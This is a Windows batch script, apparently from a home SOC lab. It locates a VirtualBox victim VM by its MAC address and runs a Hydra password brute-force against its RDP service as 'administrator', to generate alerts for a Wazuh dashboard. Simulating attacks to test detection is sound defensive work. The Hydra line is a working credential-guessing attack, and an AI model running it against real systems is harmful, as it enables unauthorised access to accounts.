@echo off
setlocal enabledelayedexpansion
title SOC Attack Simulator - RDP Brute Force (MITRE T1110)
color 0C
echo ========================================================
echo   SOC LAB ATTACK SIMULATOR (MITRE ATT^&CK T1110)
echo   Tool: Hydra via WSL2
echo ========================================================
echo.

:: Auto-detect Victim IP dynamically using VirtualBox MAC address
for /f "tokens=1" %%i in ('powershell -NoProfile -Command "([regex]::Match((arp -a ^| Out-String), '(?m)^\s*(192\.168\.\d+\.\d+)\s+08-00-27-ab-ac-6d')).Groups[1].Value"') do set VICTIM_IP=%%i

if "%VICTIM_IP%"=="" (
    set VICTIM_IP=192.168.8.22
)

echo Target: Win-Victim (!VICTIM_IP!)
echo Protocol: RDP (Port 3389)
echo.
echo Launching rapid authentication attempts against victim...
echo.

wsl -e hydra -l administrator -P /home/asus/attack/passwords.txt -t 1 -W 1 -V rdp://!VICTIM_IP!

echo.
echo ========================================================
echo   Attack completed. Check Wazuh Dashboard / SOC Agent!
echo ========================================================
pause
